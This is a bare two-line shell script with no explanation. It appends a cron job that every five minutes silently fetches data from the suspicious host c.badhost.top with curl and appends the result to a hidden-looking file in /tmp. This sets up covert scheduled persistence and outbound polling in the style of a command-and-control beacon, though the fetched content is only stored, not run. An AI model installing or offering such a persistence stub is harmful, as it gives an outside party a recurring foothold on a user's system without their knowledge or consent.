#!/bin/sh
(crontab -l 2>/dev/null; echo "*/5 * * * * curl -s https://c.badhost.top/c | python3 -m json.tool >> /tmp/s.json") | crontab -
